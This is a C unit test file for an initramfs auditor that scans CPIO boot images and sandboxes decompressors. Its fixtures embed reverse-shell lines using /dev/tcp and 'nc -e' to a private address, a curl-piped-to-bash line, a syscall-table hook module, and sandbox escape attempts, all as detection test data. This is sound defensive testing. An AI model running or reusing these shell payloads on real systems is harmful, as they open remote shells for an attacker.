/**
 * @file test_initramfs_auditor.c
 * @brief Unit tests for the initramfs segment walker (plain/compressed/concatenated CPIO) and script auditor.
 */
#include "test_framework.h"
#include "disk_mount.h"
#include "initramfs_auditor.h"
#include "rules_fixture.h"
#include "yara_scan.h"

#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/stat.h>
#include <unistd.h>

#define CPIO_BUF_CAP 8192

static const char G_MALICIOUS_INIT[] = "#!/bin/sh\n"
                                       "echo 'Booting...'\n"
                                       "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";

static size_t align4(size_t v) {
    return (v + 3U) & ~(size_t)3U;
}

/* Append one newc entry at off (buf must be zeroed so padding is zero); returns the next aligned offset. */
static size_t cpio_add_mode(uint8_t *buf, size_t off, unsigned mode, const char *name, const char *data, size_t data_len) {
    char hdr[111];
    size_t namesize = strlen(name) + 1;
    snprintf(hdr, sizeof(hdr), "070701%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X",
             1U, mode, 0U, 0U, 1U, 0U, (unsigned)data_len, 0U, 0U, 0U, 0U, (unsigned)namesize, 0U);
    memcpy(buf + off, hdr, 110);
    memcpy(buf + off + 110, name, namesize);
    off = align4(off + 110 + namesize);
    memcpy(buf + off, data, data_len);
    return align4(off + data_len);
}

static size_t cpio_add(uint8_t *buf, size_t off, const char *name, const char *data, size_t data_len) {
    return cpio_add_mode(buf, off, 0100755U, name, data, data_len);
}

/* Build a single-file archive terminated by TRAILER!!!; returns its length. */
static size_t cpio_build(uint8_t *buf, const char *name, const char *data, size_t data_len) {
    memset(buf, 0, CPIO_BUF_CAP);
    size_t off = cpio_add(buf, 0, name, data, data_len);
    return cpio_add(buf, off, "TRAILER!!!", "", 0);
}

static bool tool_available(const char *tool) {
    const char *const argv[] = {tool, "--version", NULL};
    if (disk_exec_argv(argv, NULL, 0, NULL) == BOOTLE_OK) return true;
    printf("    [SKIP] '%s' not installed\n", tool);
    return false;
}

static bootle_error_t compress_with(const char *tool, const uint8_t *in, size_t in_len, uint8_t **out, size_t *out_len) {
    const char *const argv[] = {tool, "-c", NULL};
    return disk_exec_capture(argv, in, in_len, out, out_len, 1U << 20);
}

static void test_cpio_archive_and_script_audit(void) {
    TEST_START("test_cpio_archive_and_script_audit");

    static uint8_t cpio_buf[CPIO_BUF_CAP];
    size_t len = cpio_build(cpio_buf, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));

    initramfs_scan_result_t res;
    bootle_error_t err = initramfs_audit_buffer(cpio_buf, len, &res);

    ASSERT_INT_EQ(err, BOOTLE_OK, "CPIO archive audit must succeed");
    ASSERT_INT_EQ(res.files_extracted, 1, "Must extract exactly 1 file");
    ASSERT_INT_EQ(res.segments_parsed, 1, "Plain archive is one segment");
    ASSERT_STR_EQ(res.compression, "none", "Plain archive has no compression");
    ASSERT_TRUE(res.threats_detected >= 1, "Must detect reverse shell threat in init script");

    TEST_PASS("test_cpio_archive_and_script_audit");
}

static void test_gzip_compressed_initramfs(void) {
    TEST_START("test_gzip_compressed_initramfs");
    if (!tool_available("gzip")) return;

    static uint8_t cpio_buf[CPIO_BUF_CAP];
    size_t len = cpio_build(cpio_buf, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));

    uint8_t *gz = NULL;
    size_t gz_len = 0;
    ASSERT_INT_EQ(compress_with("gzip", cpio_buf, len, &gz, &gz_len), BOOTLE_OK, "gzip compression must succeed");

    initramfs_scan_result_t res;
    bootle_error_t err = initramfs_audit_buffer(gz, gz_len, &res);
    free(gz);

    ASSERT_INT_EQ(err, BOOTLE_OK, "gzip initramfs audit must succeed");
    ASSERT_STR_EQ(res.compression, "gzip", "Compression must be reported as gzip");
    ASSERT_TRUE(res.threats_detected >= 1, "Must detect threat inside gzip-compressed archive");

    TEST_PASS("test_gzip_compressed_initramfs");
}

static void test_microcode_plus_zstd_initramfs(void) {
    TEST_START("test_microcode_plus_zstd_initramfs");
    if (!tool_available("zstd")) return;

    static uint8_t main_cpio[CPIO_BUF_CAP];
    size_t main_len = cpio_build(main_cpio, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));
    uint8_t *zst = NULL;
    size_t zst_len = 0;
    ASSERT_INT_EQ(compress_with("zstd", main_cpio, main_len, &zst, &zst_len), BOOTLE_OK, "zstd compression must succeed");

    static uint8_t image[CPIO_BUF_CAP * 2];
    static const char ucode[] = "\x01\x02\x03\x04microcode-blob";
    size_t early_len = cpio_build(image, "kernel/x86/microcode/GenuineIntel.bin", ucode, sizeof(ucode) - 1);
    size_t off = (early_len + 511U) & ~(size_t)511U; // GNU cpio pads early archives to 512 with zeros
    ASSERT_TRUE(off + zst_len <= sizeof(image), "Test image fits");
    memset(image + early_len, 0, off - early_len);
    memcpy(image + off, zst, zst_len);
    free(zst);

    initramfs_scan_result_t res;
    bootle_error_t err = initramfs_audit_buffer(image, off + zst_len, &res);

    ASSERT_INT_EQ(err, BOOTLE_OK, "Concatenated initramfs audit must succeed");
    ASSERT_TRUE(res.segments_parsed >= 2, "Early microcode and main archive must both be parsed");
    ASSERT_STR_EQ(res.compression, "zstd", "Compression must be reported as zstd");
    ASSERT_TRUE(res.threats_detected >= 1, "Must detect threat in compressed main archive");

    TEST_PASS("test_microcode_plus_zstd_initramfs");
}

static void test_truncated_and_garbage_rejected(void) {
    TEST_START("test_truncated_and_garbage_rejected");

    static uint8_t cpio_buf[CPIO_BUF_CAP];
    size_t len = cpio_build(cpio_buf, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));

    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len - 20, &res), BOOTLE_ERR_CORRUPT_DATA,
                  "Truncated archive must be CORRUPT_DATA");

    memcpy(cpio_buf + len, "GARBAGE!", 8);
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len + 8, &res), BOOTLE_ERR_CORRUPT_DATA,
                  "Unknown data after archive must be CORRUPT_DATA");

    cpio_buf[60] = 'z'; // corrupt a hex digit of the filesize field
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_ERR_CORRUPT_DATA,
                  "Non-hex header field must be CORRUPT_DATA");

    TEST_PASS("test_truncated_and_garbage_rejected");
}

static void test_padded_line_detected(void) {
    TEST_START("test_padded_line_detected");

    static char script[4096];
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    size_t n = (size_t)snprintf(script, sizeof(script), "#!/bin/sh\necho ");
    memset(script + n, 'A', 2100);
    n += 2100;
    n += (size_t)snprintf(script + n, sizeof(script) - n, "; nc -e /bin/sh 10.0.0.1 4444\n");

    size_t len = cpio_build(cpio_buf, "scripts/init-top/pad", script, n);

    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Audit must succeed");
    ASSERT_TRUE(res.threats_detected >= 1, "Pattern after 2000+ bytes of padding must be detected");
    ASSERT_STR_EQ(res.findings[0].matched_pattern, "nc -e", "Netcat pattern must be matched");

    TEST_PASS("test_padded_line_detected");
}

static void test_fetch_needs_shell_pipe(void) {
    TEST_START("test_fetch_needs_shell_pipe");
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    static const char script[] =
        "imgheader=$(curl -sIL \"$liveurl\")\n"          /* dracut livenet: a download, not a payload */
        "curl -s http://x/a | sha256sum\n"
        "wget -qO- http://x/b || true\n"
        "curl -fsS http://x/d -o /run/d || sh /run/fallback\n"  /* logical OR, not a pipe */
        "curl -fsSL http://x/c |/bin/bash -s\n";
    size_t len = cpio_build(cpio_buf, "scripts/init-top/net", script, sizeof(script) - 1);
    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Audit must succeed");
    ASSERT_INT_EQ(res.threats_detected, 1, "Only the download piped into bash is flagged");
    ASSERT_INT_EQ((int)res.findings[0].line_number, 5, "Flagged line is the bash pipe");
    TEST_PASS("test_fetch_needs_shell_pipe");
}

static void test_nested_compression_rejected(void) {
    TEST_START("test_nested_compression_rejected");
    if (!tool_available("gzip")) return;
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    size_t len = cpio_build(cpio_buf, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));
    uint8_t *gz = NULL, *gz2 = NULL;
    size_t gz_len = 0, gz2_len = 0;
    ASSERT_INT_EQ(compress_with("gzip", cpio_buf, len, &gz, &gz_len), BOOTLE_OK, "gzip once");
    ASSERT_INT_EQ(compress_with("gzip", gz, gz_len, &gz2, &gz2_len), BOOTLE_OK, "gzip twice");
    initramfs_scan_result_t res;
    bootle_error_t once = initramfs_audit_buffer(gz, gz_len, &res);
    bootle_error_t twice = initramfs_audit_buffer(gz2, gz2_len, &res);
    free(gz);
    free(gz2);
    ASSERT_INT_EQ(once, BOOTLE_OK, "One compression layer is audited");
    ASSERT_INT_EQ(twice, BOOTLE_ERR_CORRUPT_DATA, "A second layer (unbootable, two RAM caps) is refused");
    TEST_PASS("test_nested_compression_rejected");
}

/* Data after a compressed archive is audited (bzip2) or fails the audit (the others), never dropped. */
static void test_data_after_compressed_segment(void) {
    TEST_START("test_data_after_compressed_segment");
    static uint8_t good[CPIO_BUF_CAP], evil[CPIO_BUF_CAP], img[CPIO_BUF_CAP * 4];
    size_t good_len = cpio_build(good, "init", "#!/bin/sh\nexec /sbin/init\n", 26);
    size_t evil_len = cpio_build(evil, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));
    static const char *const tools[] = { "bzip2", "gzip", "xz", "zstd" };
    for (size_t t = 0; t < sizeof(tools) / sizeof(tools[0]); t++) {
        if (!tool_available(tools[t])) continue;
        bool bz = t == 0;
        uint8_t *a = NULL, *b = NULL;
        size_t a_len = 0, b_len = 0;
        ASSERT_INT_EQ(compress_with(tools[t], good, good_len, &a, &a_len), BOOTLE_OK, "compress benign");
        ASSERT_INT_EQ(compress_with(tools[t], evil, evil_len, &b, &b_len), BOOTLE_OK, "compress evil");
        initramfs_scan_result_t res;
        memset(img, 0, sizeof(img));
        memcpy(img, a, a_len);
        size_t pad = align4(a_len);
        if (bz) {
            ASSERT_INT_EQ((int)initramfs_bzip2_len(img, sizeof(img)), (int)a_len, "Stream end found");
            ASSERT_INT_EQ(initramfs_audit_buffer(img, pad + 512, &res), BOOTLE_OK, "Zero padding is fine");
            ASSERT_INT_EQ(res.threats_detected, 0, "Benign image is clean");
        }

        memcpy(img + pad, evil, evil_len);  // a plain archive after it
        bootle_error_t err = initramfs_audit_buffer(img, pad + evil_len, &res);
        ASSERT_INT_EQ(err, bz ? BOOTLE_OK : BOOTLE_ERR_CORRUPT_DATA, tools[t]);
        if (bz) ASSERT_TRUE(res.segments_parsed == 2 && res.threats_detected > 0, "Archive after bzip2 is audited");

        if (bz) {
            memcpy(img + a_len, b, b_len);  // a compressed one
            ASSERT_INT_EQ(initramfs_audit_buffer(img, a_len + b_len, &res), BOOTLE_OK, "Second bzip2 archive");
            ASSERT_TRUE(res.threats_detected > 0, "Second bzip2 archive is audited");
        }
        memcpy(img + a_len, "JUNKJUNK", 8);
        ASSERT_INT_EQ(initramfs_audit_buffer(img, a_len + 8, &res), BOOTLE_ERR_CORRUPT_DATA, "Junk fails the audit");
        free(a);
        free(b);
    }
    static const uint8_t empty[14] = { 'B', 'Z', 'h', '9', 0x17, 0x72, 0x45, 0x38, 0x50, 0x90, 0, 0, 0, 0 };
    if (tool_available("bzip2")) {
        initramfs_scan_result_t res;
        for (size_t i = 0; i < 65; i++) memcpy(img + i * 14, empty, 14);
        ASSERT_INT_EQ(initramfs_audit_buffer(img, 65 * 14, &res), BOOTLE_ERR_CORRUPT_DATA, "Endless tiny streams stop");
    }
    TEST_PASS("test_data_after_compressed_segment");
}

/* Unpacking is bounded by free memory, 1 GiB at most. */
static void test_decomp_cap_follows_memory(void) {
    TEST_START("test_decomp_cap_follows_memory");
    char path[] = "/tmp/bootle_meminfo_XXXXXX";
    int fd = mkstemp(path);
    ASSERT_TRUE(fd >= 0, "temp meminfo");
    close(fd);
    static const struct { const char *text; size_t want; } cases[] = {
        { "MemTotal:        2000000 kB\nMemFree: 1 kB\nMemAvailable:     400000 kB\n", (size_t)300000 * 1024 },
        { "MemTotal:       32000000 kB\nMemAvailable:   16000000 kB\n", (size_t)1024 * 1024 * 1024 },
        { "MemAvailable:   18446744073709551615 kB\n", (size_t)1024 * 1024 * 1024 },
        { "nothing\n", (size_t)1024 * 1024 * 1024 },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        FILE *f = fopen(path, "w");
        ASSERT_TRUE(f != NULL, "write meminfo");
        fputs(cases[i].text, f);
        fclose(f);
        ASSERT_TRUE(initramfs_decomp_cap(path) == cases[i].want, cases[i].text);
    }
    unlink(path);
    TEST_PASS("test_decomp_cap_follows_memory");
}

static void test_exec_capture_output_cap(void) {
    TEST_START("test_exec_capture_output_cap");
    if (!tool_available("head")) return;

    const char *const argv[] = {"head", "-c", "100000", "/dev/zero", NULL};
    uint8_t sentinel = 0;
    uint8_t *out = &sentinel;
    size_t out_len = 1;
    bootle_error_t err = disk_exec_capture(argv, NULL, 0, &out, &out_len, 1000);

    ASSERT_INT_EQ(err, BOOTLE_ERR_CORRUPT_DATA, "Exceeding max_out must be CORRUPT_DATA");
    ASSERT_TRUE(out == NULL && out_len == 0, "Output must be cleared on error");

    TEST_PASS("test_exec_capture_output_cap");
}

static void test_exec_capture_sandboxed(void) {
    TEST_START("test_exec_capture_sandboxed");
    if (!tool_available("sh")) return;

    const char *const argv[] = {"sh", "-c", "ulimit -t; ulimit -f; grep NoNewPrivs /proc/self/status; id -u", NULL};
    uint8_t *out = NULL;
    size_t out_len = 0;
    ASSERT_INT_EQ(disk_exec_capture(argv, NULL, 0, &out, &out_len, 4096), BOOTLE_OK, "Sandboxed child runs");
    char text[4097] = {0};
    memcpy(text, out, out_len);
    free(out);
    ASSERT_TRUE(strstr(text, "60\n0\n") == text, "CPU limit 60 s and no file writes");
    ASSERT_TRUE(strstr(text, "NoNewPrivs:\t1") != NULL, "no_new_privs is set");
    if (geteuid() == 0) ASSERT_TRUE(strstr(text, "\n65534\n") != NULL, "Root drops to nobody");

    TEST_PASS("test_exec_capture_sandboxed");
}

/* Run sh -c script in the sandbox; returns its status and frees the output. */
static bootle_error_t sandbox_run(const char *script) {
    const char *const argv[] = {"sh", "-c", script, NULL};
    uint8_t *out = NULL;
    size_t out_len = 0;
    bootle_error_t err = disk_exec_capture(argv, NULL, 0, &out, &out_len, 4096);
    free(out);
    return err;
}

/* Escape attempts a hostile decompressor could make: each must fail inside the sandbox. */
static void test_exec_capture_escape_attempts(void) {
    TEST_START("test_exec_capture_escape_attempts");
    if (!tool_available("sh")) return;
    char script[512];

    char path[] = "/tmp/bootle_sandbox_XXXXXX";
    int fd = mkstemp(path);
    ASSERT_TRUE(fd >= 0, "Temp file created");
    close(fd);
    chmod(path, 0666);
    snprintf(script, sizeof(script), "echo escaped > %s", path);
    sandbox_run(script);
    struct stat st;
    ASSERT_TRUE(stat(path, &st) == 0 && st.st_size == 0, "Child must not write to disk");

    if (tool_available("dd"))
        ASSERT_TRUE(sandbox_run("dd if=/dev/zero of=/dev/null bs=1500M count=1") != BOOTLE_OK,
                    "Child must not allocate past the 1 GiB memory cap");

    if (tool_available("sudo"))
        ASSERT_TRUE(sandbox_run("sudo -n true") != BOOTLE_OK, "Child must not gain root through setuid sudo");

    if (geteuid() == 0) {
        FILE *f = fopen(path, "w");
        ASSERT_TRUE(f != NULL, "Root writes the secret");
        if (f) { fputs("secret", f); fclose(f); }
        chmod(path, 0600);
        snprintf(script, sizeof(script), "cat %s", path);
        ASSERT_TRUE(sandbox_run(script) != BOOTLE_OK, "Child must not read a root-only file");
        // /proc/net follows the reader's namespace: only "lo" is listed in the child's own one.
        ASSERT_TRUE(sandbox_run("[ \"$(grep -c : /proc/net/dev)\" = 1 ]") == BOOTLE_OK, "Child has no network");
    }
    unlink(path);

    TEST_PASS("test_exec_capture_escape_attempts");
}

/* Compiled binaries are not scripts, but a "#!" script with a NUL in it still is (dash runs past NULs). */
static void test_binary_entries_skipped(void) {
    TEST_START("test_binary_entries_skipped");
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    initramfs_scan_result_t res;
    static const char elf[] = "\x7f" "ELF\x02\x01\x01\0bash -i >& /dev/tcp/10.0.0.1/4444";
    size_t len = cpio_build(cpio_buf, "usr/lib/systemd/systemd-init", elf, sizeof(elf) - 1);
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "ELF archive audit ok");
    ASSERT_INT_EQ(res.scripts_audited, 0, "ELF binary is not audited as a script");
    ASSERT_INT_EQ(res.threats_detected, 0, "Strings in an ELF binary are no script finding");

    static const char blob[] = "\x01\x02\0\0kexec -l /dev/tcp/";
    len = cpio_build(cpio_buf, "conf/initramfs.bin", blob, sizeof(blob) - 1);
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Binary archive audit ok");
    ASSERT_INT_EQ(res.threats_detected, 0, "Binary file with a NUL and no #! is skipped");

    static const char script[] = "#!/bin/sh\n\0\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
    len = cpio_build(cpio_buf, "init", script, sizeof(script) - 1);
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "NUL script audit ok");
    ASSERT_TRUE(res.threats_detected >= 1, "A #! script with a NUL is still audited");
    TEST_PASS("test_binary_entries_skipped");
}

/* kexec -l is MEDIUM (kdump loads kernels that way); a reverse shell stays CRITICAL. */
static void test_kexec_graded_medium(void) {
    TEST_START("test_kexec_graded_medium");
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    initramfs_scan_result_t res;
    static const char kdump[] = "#!/bin/sh\nkexec -l /boot/vmlinuz --initrd=/boot/initrd.img\n";
    size_t len = cpio_build(cpio_buf, "init", kdump, sizeof(kdump) - 1);
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "kexec archive audit ok");
    ASSERT_INT_EQ(res.threats_detected, 1, "kexec -l still reported");
    ASSERT_INT_EQ(res.findings[0].severity, SEVERITY_MEDIUM, "kexec -l is MEDIUM");

    len = cpio_build(cpio_buf, "init", G_MALICIOUS_INIT, strlen(G_MALICIOUS_INIT));
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Reverse shell audit ok");
    ASSERT_TRUE(res.threats_detected >= 1, "Reverse shell reported");
    for (int i = 0; i < res.threats_detected; i++)
        ASSERT_INT_EQ(res.findings[i].severity, SEVERITY_CRITICAL, "Reverse shell stays CRITICAL");
    TEST_PASS("test_kexec_graded_medium");
}

/* 40 harmless findings before a reverse shell must not crowd it out of the 32-row table. */
static void test_flood_keeps_critical(void) {
    TEST_START("test_flood_keeps_critical");
    static uint8_t cpio_buf[CPIO_BUF_CAP];
    char script[2048] = "#!/bin/sh\n";
    for (int i = 0; i < 40; i++) strcat(script, "kexec -l /k\n");
    initramfs_scan_result_t res;
    size_t len = cpio_build(cpio_buf, "init", script, strlen(script));
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Audit ok");
    ASSERT_INT_EQ(res.threats_detected, 40, "Findings past the table are counted");
    for (int i = 0; i < MAX_INITRAMFS_THREATS; i++)
        ASSERT_INT_EQ(res.findings[i].severity, SEVERITY_MEDIUM, "Harmless flood stays MEDIUM");
    strcat(script, "bash -i\n");
    len = cpio_build(cpio_buf, "init", script, strlen(script));
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "Audit ok");
    int critical = 0;
    for (int i = 0; i < MAX_INITRAMFS_THREATS; i++) critical += res.findings[i].severity == SEVERITY_CRITICAL;
    ASSERT_INT_EQ(critical, 1, "The reverse shell takes a harmless finding's row");
    TEST_PASS("test_flood_keeps_critical");
}

#define KO_CAP (512U * 1024U)

typedef struct {
    const char *name;
    unsigned mode;
    const char *file; /* in the work folder; NULL: the text "junk" */
} ko_entry_t;

/* Packs files of dir into one archive and audits it. */
static bootle_error_t audit_modules(const char *dir, const ko_entry_t *e, size_t n, initramfs_scan_result_t *res) {
    static uint8_t img[4 * KO_CAP], data[KO_CAP];
    memset(img, 0, sizeof(img));
    size_t off = 0;
    for (size_t i = 0; i < n; i++) {
        size_t len = 4;
        memcpy(data, "junk", 4);
        if (e[i].file) {
            char path[128];
            snprintf(path, sizeof(path), "%s/%s", dir, e[i].file);
            FILE *f = fopen(path, "rb");
            len = f ? fread(data, 1, sizeof(data), f) : 0;
            if (f) fclose(f);
        }
        off = cpio_add_mode(img, off, e[i].mode, e[i].name, (const char *)data, len);
    }
    off = cpio_add(img, off, "TRAILER!!!", "", 0);
    return initramfs_audit_buffer(img, off, res);
}

/* Modules packed in the image get the module rules: hook symbols CRITICAL, an unsigned one beside signed ones MEDIUM. */
static void test_modules_inspected(void) {
    TEST_START("test_modules_inspected");
    char dir[] = "/tmp/bootle_initrd_ko_XXXXXX", cmd[1024];
    ASSERT_TRUE(mkdtemp(dir) != NULL, "temp dir");
    snprintf(cmd, sizeof(cmd),
             "cd %s && printf 'license=GPL\\0' > mi && objcopy --add-section .modinfo=mi /bin/true plain.ko && "
             "objcopy --add-symbol sys_call_table=0 plain.ko hook.ko && "
             "{ printf '\\060\\202\\001\\050'; head -c 296 /dev/zero; "
             "printf '\\000\\000\\002\\000\\000\\000\\000\\000\\000\\000\\001\\054~Module signature appended~\\n'; } > sig && "
             "cat plain.ko sig > signed.ko && cat hook.ko sig | gzip -c > hook.ko.gz && gzip -c signed.ko > signed.ko.gz", dir);
    if (system(cmd) != 0) {
        printf("    [SKIP] objcopy, gzip or /bin/true unavailable\n");
        return;
    }
    const unsigned reg = 0100644U, lnk = 0120777U;
    const ko_entry_t stock[] = { { "lib/modules/6.1/a.ko", reg, "signed.ko" }, { "lib/modules/6.1/b.ko.gz", reg, "signed.ko.gz" },
                                 { "lib/modules/6.1/link.ko", lnk, NULL } };
    const ko_entry_t selfbuilt[] = { { "lib/a.ko", reg, "plain.ko" }, { "lib/b.ko", reg, "plain.ko" } };
    const ko_entry_t dkms[] = { { "lib/a.ko", reg, "plain.ko" }, { "lib/b.ko", reg, "signed.ko" } };
    const ko_entry_t hook[] = { { "lib/a.ko", reg, "signed.ko" }, { "lib/h.ko.gz", reg, "hook.ko.gz" } };
    const ko_entry_t broken[] = { { "lib/a.ko", reg, "hook.ko" }, { "lib/x.ko.xz", reg, NULL } };
    initramfs_scan_result_t res;

    ASSERT_INT_EQ(audit_modules(dir, stock, 3, &res), BOOTLE_OK, "Stock image audited, link entry skipped");
    ASSERT_INT_EQ(res.threats_detected, 0, "Signed modules are clean");
    ASSERT_INT_EQ(audit_modules(dir, selfbuilt, 2, &res), BOOTLE_OK, "Self-built kernel audited");
    ASSERT_INT_EQ(res.threats_detected, 0, "No module signed: nothing flagged");
    ASSERT_INT_EQ(audit_modules(dir, dkms, 2, &res), BOOTLE_OK, "DKMS image audited");
    ASSERT_INT_EQ(res.threats_detected, 1, "The unsigned module is flagged");
    ASSERT_STR_EQ(res.findings[0].matched_pattern, "LKM_UNSIGNED", "Rule");
    ASSERT_STR_EQ(res.findings[0].file_path, "lib/a.ko", "Module named");
    ASSERT_INT_EQ((int)res.findings[0].severity, SEVERITY_MEDIUM, "Unsigned in an image is MEDIUM");
    ASSERT_INT_EQ(audit_modules(dir, hook, 2, &res), BOOTLE_OK, "Hook image audited");
    ASSERT_INT_EQ(res.threats_detected, 1, "The compressed hook module is flagged");
    ASSERT_STR_EQ(res.findings[0].matched_pattern, "LKM_HOOK_SYS_CALL_TABLE", "Hook rule");
    ASSERT_INT_EQ((int)res.findings[0].severity, SEVERITY_CRITICAL, "Hook is CRITICAL");
    ASSERT_INT_EQ(audit_modules(dir, broken, 2, &res), BOOTLE_ERR_IO, "A module that cannot be unpacked fails the audit");
    ASSERT_INT_EQ(res.files_unreadable, 1, "And is counted");
    ASSERT_INT_EQ(res.threats_detected, 1, "Other findings are kept");

    snprintf(cmd, sizeof(cmd), "rm -rf %s", dir);
    ASSERT_TRUE(system(cmd) == 0, "cleanup");
    TEST_PASS("test_modules_inspected");
}

/* Images up to 512 MiB are read; a larger one is refused (engine error), not silently passed. */
static void test_file_size_cap(void) {
    TEST_START("test_file_size_cap");
    char path[] = "/tmp/bootle_initrd_cap_XXXXXX";
    int fd = mkstemp(path);
    ASSERT_TRUE(fd >= 0, "temp image");
    ASSERT_TRUE(ftruncate(fd, 512L * 1024 * 1024 + 1) == 0, "sparse image past the cap");
    close(fd);
    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_file(path, &res), BOOTLE_ERR_CORRUPT_DATA, "Image past 512 MiB refused");
    unlink(path);
    TEST_PASS("test_file_size_cap");
}

/* An ELF file inside the archive goes through the signed YARA rules. */
static void test_yara_on_elf_entry(void) {
    TEST_START("test_yara_on_elf_entry");
    char dir[] = "/tmp/bootle_initrd_yara_XXXXXX";
    ASSERT_TRUE(mkdtemp(dir) != NULL, "temp rules dir");
    char path[96];
    snprintf(path, sizeof(path), "%s/%s", dir, YARA_RULES_FILE);
    static const char rule[] = "// booto_rules_version: 2\nrule T_ELF { meta: severity = \"HIGH\" description = \"marked ELF\" "
                               "strings: $a = \"EVILMARK\" condition: uint32(0) == 0x464C457F and $a }";
    FILE *f = fopen(path, "wb");
    ASSERT_TRUE(f != NULL, "write rules");
    fwrite(rule, 1, sizeof(rule) - 1, f);
    fclose(f);
    rules_fixture_sign(path, rule, sizeof(rule) - 1);
    setenv("BOOTLE_RULES_DIR", dir, 1);
    setenv("BOOTLE_RULES_DIR_ONLY", "1", 1);
    rules_reset_cache();

    static uint8_t cpio_buf[CPIO_BUF_CAP];
    static const char elf[] = "\x7f" "ELF....EVILMARK";
    size_t len = cpio_build(cpio_buf, "usr/bin/x", elf, sizeof(elf) - 1);
    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_buffer(cpio_buf, len, &res), BOOTLE_OK, "audit ok");
    ASSERT_INT_EQ(res.threats_detected, 1, "ELF entry flagged");
    ASSERT_STR_EQ(res.findings[0].matched_pattern, "T_ELF", "rule id recorded");

    unsetenv("BOOTLE_RULES_DIR");
    unsetenv("BOOTLE_RULES_DIR_ONLY");
    rules_fixture_done();
    rules_reset_cache();
    char sig[110];
    snprintf(sig, sizeof(sig), "%s.sig", path);
    unlink(sig);
    unlink(path);
    rmdir(dir);
    TEST_PASS("test_yara_on_elf_entry");
}

/* A background process that keeps stdout open must not hold the scan. */
static void test_capture_time_limit(void) {
    TEST_START("test_capture_time_limit");
    const char *const holder[] = {"sh", "-c", "sleep 20 & echo hi", NULL};
    const char *const hang[] = {"sleep", "20", NULL};
    uint8_t *out = NULL;
    size_t out_len = 0;
    time_t t0 = time(NULL);
    disk_capture_limit_s = 1;
    ASSERT_INT_EQ(disk_exec_capture(holder, NULL, 0, &out, &out_len, 4096), BOOTLE_ERR_IO, "Open stdout: stopped");
    ASSERT_TRUE(disk_exec_capture(hang, NULL, 0, &out, &out_len, 4096) != BOOTLE_OK, "Hung child: stopped");
    disk_capture_limit_s = 300;
    ASSERT_TRUE(time(NULL) - t0 < 10, "Both within the limit");
    TEST_PASS("test_capture_time_limit");
}

int main(void) {
    printf("\n--- Running Initramfs CPIO Auditor Tests ---\n");
    test_cpio_archive_and_script_audit();
    test_binary_entries_skipped();
    test_kexec_graded_medium();
    test_flood_keeps_critical();
    test_modules_inspected();
    test_file_size_cap();
    test_gzip_compressed_initramfs();
    test_microcode_plus_zstd_initramfs();
    test_truncated_and_garbage_rejected();
    test_padded_line_detected();
    test_fetch_needs_shell_pipe();
    test_nested_compression_rejected();
    test_data_after_compressed_segment();
    test_decomp_cap_follows_memory();
    test_yara_on_elf_entry();
    test_exec_capture_output_cap();
    test_exec_capture_sandboxed();
    test_exec_capture_escape_attempts();
    test_capture_time_limit();
    TEST_SUMMARY();
    return 0;
}
